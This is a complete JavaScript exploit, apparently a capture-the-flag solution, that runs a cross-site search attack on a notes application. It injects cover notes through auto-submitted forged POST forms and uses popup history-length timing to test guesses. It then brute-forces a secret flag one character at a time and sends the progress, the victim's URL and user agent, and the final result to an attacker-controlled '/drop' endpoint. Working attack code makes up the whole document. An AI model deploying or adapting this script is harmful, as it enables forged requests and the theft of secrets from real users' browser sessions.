(async () => {
  const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
  const rtok = () => { try { if (window.__RES__) return window.__RES__; const el = document.getElementById('team'); return el ? el.value : ''; } catch (e) { return ''; } };
  const drop = async (tok, body, method) => {
    const opt = method === 'POST' ? { method: 'POST', body: body == null ? '' : body } : { cache: 'no-store' };
    const r = await fetch('/drop?t=' + encodeURIComponent(tok), opt);
    return await r.text();
  };
  const openPopup = () => window.open('about:blank', '_blank', 'width=320,height=240');
  const T0 = Date.now();
  const now = () => Math.round((Date.now() - T0) / 100) / 10;
  const HIST = [];
  async function log(k, v) {
    try {
      HIST.push({ t: now(), k, v });
      while (JSON.stringify(HIST).length > 3800) HIST.shift();
      await drop(rtok(), JSON.stringify(HIST), 'POST');
    } catch (e) {}
  }
  const CFG = window.__CFG2__ || {};
  const A = CFG.alphabet || 'abcdefghijklmnopqrstuvwxyz0123456789_{}-ABCDEFGHIJKLMNOPQRSTUVWXYZ';
  const ORDER = CFG.order || 'etaoinshrdlucmfwypvbgkqjxz_0123456789{}-ABCDEFGHIJKLMNOPQRSTUVWXYZ';
  const HOSTS = CFG.hosts || ['http://vault:3000', 'http://vault.wrapped.local:3001'];
  const LI = 25, TARGET = 2359, INJ_DEADLINE = CFG.deadline || 100000;
  let L = null;

  // de Bruijn cover
  function deBruijn(k, n) {
    const a = new Array(k * n).fill(0), seq = [];
    (function db(t, p) {
      if (t > n) { if (n % p === 0) for (let j = 1; j <= p; j++) seq.push(a[j]); }
      else {
        a[t] = a[t - p]; db(t + 1, p);
        for (let j = a[t - p] + 1; j < k; j++) { a[t] = j; db(t + 1, t); }
      }
    })(1, 1);
    return seq;
  }
  function splitCover(seq, noteLen) {
    const Ls = seq.length, step = noteLen - 2, notes = [];
    for (let start = 0; start < Ls; start += step) {
      let s = '';
      for (let i = 0; i < noteLen; i++) s += A[seq[(start + i) % Ls]];
      notes.push(s);
      if (start + step >= Ls) break;
    }
    return notes;
  }
  const cover = (() => { const seq = deBruijn(A.length, 3); return [...splitCover(seq, 761), ...splitCover(seq, 761), ...splitCover(seq, 762)]; })();
  const sums = (() => {
    const m = new Map();
    for (const note of cover) {
      const seen = new Set();
      for (let i = 0; i + 3 <= note.length; i++) seen.add(note.slice(i, i + 3));
      for (const g of seen) m.set(g, (m.get(g) || 0) + note.length);
    }
    return m;
  })();
  const sumsOk = (q) => (sums.get(q) || 0) === 2284;

  // popups / measurement
  const pool = [];
  const live = () => pool.filter((p) => p && !p.closed);
  function getPop() {
    const lp = live();
    if (lp.length) return lp[0];
    const w = openPopup();
    if (w) pool.push(w);
    return w;
  }
  async function histLen(w) {
    try { return w.history.length; } catch (e) {
      try { w.location = 'about:blank'; } catch (e2) {}
      await sleep(80);
      try { return w.history.length; } catch (e3) { return 0; }
    }
  }
  async function resetIfFull(w) {
    if ((await histLen(w)) > 44) {
      try { w.close(); } catch (e) {}
      await sleep(80);
      const w2 = openPopup();
      if (w2) pool.push(w2);
      return w2;
    }
    return w;
  }
  async function measureRaw(vault, q, pad, w) {
    w = await resetIfFull(w);
    if (!w) return -1;
    const url = vault + '/?query=' + encodeURIComponent(q) + '&pad=' + 'P'.repeat(pad) + '&r=' + Math.random().toString(36).slice(2, 8).padEnd(6, 'x');
    w.location = 'about:blank'; await sleep(120);
    const h0 = await histLen(w);
    await sleep(60);
    w.location = url + '#a'; await sleep(400);
    w.location = url + '#b'; await sleep(400);
    w.location = 'about:blank'; await sleep(150);
    return (await histLen(w)) - h0;
  }
  async function calibrate(vault) {
    let lo = 14000, hi = 16800;
    const w = getPop();
    if (!w) return null;
    const d0 = await measureRaw(vault, '~', lo, w);
    if (d0 !== 3) { lo = 15200; hi = 16200; }
    while (hi - lo > 1) {
      const mid = (lo + hi) >> 1;
      const d = await measureRaw(vault, '~', mid, w);
      if (d === 3) lo = mid; else hi = mid;
    }
    L = lo;
    return L;
  }
  async function inject(vault, note) {
    if (Date.now() - T0 > INJ_DEADLINE) return false;
    const w = getPop();
    if (!w) return false;
    w.location = 'about:blank'; await sleep(30);
    const d = w.document;
    d.open();
    d.write('<!doctype html><form method="POST" action="' + vault + '/new"><input name="note" value="' + note.replace(/&/g, '&amp;').replace(/"/g, '&quot;') + '"></form>');
    d.close();
    d.forms[0].submit();
    await sleep(250);
    try { w.location = 'about:blank'; } catch (e) {}
    return true;
  }
  async function test(vault, q) {
    if (!sumsOk(q)) return 'X';
    for (let i = 0; i < 3; i++) {
      const d = await measureRaw(vault, q, L - (q.length - 1), getPop());
      if (d === 2 || d === 3) return d;
      await sleep(150);
    }
    return -1;
  }

  try {
    for (let i = 0; i < 60; i++) { if (document.getElementById('team')) break; await sleep(50); }
    await log('start', { href: location.href, res: rtok(), ua: navigator.userAgent });
    const reach = {};
    for (const h of HOSTS) {
      try { const t = Date.now(); await fetch(h + '/', { mode: 'no-cors', credentials: 'include' }); reach[h] = 'ok ' + (Date.now() - t); }
      catch (e) { reach[h] = 'ERR'; }
    }
    await log('reach', reach);
    const liveH = HOSTS.filter((h) => reach[h].startsWith('ok'));
    if (!liveH.length) return;
    const vault = liveH[0];
    const w = getPop();
    await log('popup', !!w);
    if (!w) return;
    const cal = await calibrate(vault);
    await log('cal', cal);
    if (!cal) return;
    const probeQ = sumsOk('zzz') ? 'zzz' : (sumsOk('qqq') ? 'qqq' : null);
    if (probeQ) await log('diag_pre', { q: probeQ, d: await measureRaw(vault, probeQ, L - 2, getPop()), hl: await histLen(getPop()) });

    // inject cover
    await log('cover', { n: cover.length, chars: cover.reduce((a, b) => a + b.length, 0) });
    let injected = 0;
    for (const n of cover) { if (await inject(vault, n)) injected++; }
    await log('inj', { injected, t: now() });
    if (probeQ) await log('diag_post', { q: probeQ, d: await measureRaw(vault, probeQ, L - 2, getPop()), hl: await histLen(getPop()) });

    // bootstrap
    const cands = CFG.cands || ['fla', 'Fla', 'ctf', 'CTF', 'bac', 'Bac', 'BD{', 'bdc', 'bct', 'htb', 'HTB', 'p1c', 'pco', 'vau', 'Vau', 'wra', 'Wra', 'gif', 'Gif', 'you', 'You', 'the', 'The'];
    let p = null;
    for (const c of cands) { const d = await test(vault, c); await log('boot', { c, d }); if (d === 2) { p = c; break; } }
    await log('prefix', p);
    if (!p) return;

    for (let step = 0; step < 60; step++) {
      let hit = null;
      for (const c of ORDER) {
        const q = p.slice(-2) + c;
        if (!sumsOk(q)) continue;
        const d = await test(vault, q);
        if (d === 2) { hit = c; break; }
      }
      await log('pos', { p, hit });
      if (!hit) break;
      p += hit;
      if (hit === '}') break;
    }
    await log('final', p);
  } catch (e) {
    await log('fatal', String(e && e.stack || e));
  }
})()
